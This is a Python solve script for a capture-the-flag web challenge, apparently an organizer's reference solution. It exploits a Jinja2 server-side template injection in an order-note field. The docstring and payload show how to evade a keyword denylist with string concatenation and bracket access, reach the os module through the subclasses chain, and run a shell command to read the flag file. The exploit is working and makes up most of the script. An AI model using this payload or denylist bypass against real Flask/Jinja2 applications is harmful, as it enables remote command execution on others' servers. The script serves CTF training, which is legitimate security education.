#!/usr/bin/env python3
"""
Reference solve for Curly Zest.

Chains the classic Jinja2 SSTI gadget (MRO/subclasses traversal to
reach `os`, then os.popen) while dodging the app's substring denylist:
  - `~` string concatenation builds every banned keyword (class, mro,
    subclasses, popen, the double-underscore of every dunder) at
    RENDER time, so none of them appears as a contiguous substring in
    the raw request body the filter inspects.
  - `[]` bracket attribute access is used everywhere instead of dot
    notation, since bracket access falls back to getattr() and can
    take a dynamically-built (concatenated) name -- dot notation needs
    a static identifier and can't.
  - No `{% for %}` or comprehension is needed: index 206 into
    ''.__class__.__mro__[1].__subclasses__() is `contextlib.
    _GeneratorContextManagerBase` in the exact pinned image this
    challenge ships (Python 3.11-slim, gunicorn 22.0.0, Flask 3.0.3,
    Jinja2 3.1.4) -- verified empirically against the actual running
    gunicorn worker (see organizer/README.md). Its __init__.__globals__
    contains a live reference to the `os` module.

If you change the Python/Flask/Jinja2/gunicorn versions pinned in
Dockerfile/requirements.txt, this index WILL need to be re-derived --
see organizer/README.md for how.

Usage: python3 solve.py http://localhost:5003
"""
import re
import sys

import requests

GADGET_INDEX = 206

PAYLOAD = (
    "{{ ''['_'~'_cla'~'ss_'~'_']['_'~'_mr'~'o_'~'_'][1]"
    f"['_'~'_subclas'~'ses_'~'_']()[{GADGET_INDEX}]"
    "['_'~'_init_'~'_']['_'~'_globa'~'ls_'~'_']['os']"
    "['po'~'pen']('cat /flag.txt').read() }}"
)


def main():
    base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:5003"

    s = requests.Session()
    r = s.post(f"{base}/order", data={"item_id": "lz-classic", "customer_name": "Exploit"})
    r.raise_for_status()

    r = s.post(f"{base}/note", data={"note": PAYLOAD})
    r.raise_for_status()

    conf = s.get(f"{base}/confirmation")
    conf.raise_for_status()

    m = re.search(r"L3m0n\{[0-9a-fA-F]{32}\}", conf.text)
    if not m:
        print("[-] No flag found in confirmation page. Full note box:")
        idx = conf.text.find("note-box")
        print(conf.text[idx:idx + 300])
        sys.exit(1)

    print(f"[+] FLAG: {m.group(0)}")


if __name__ == "__main__":
    main()
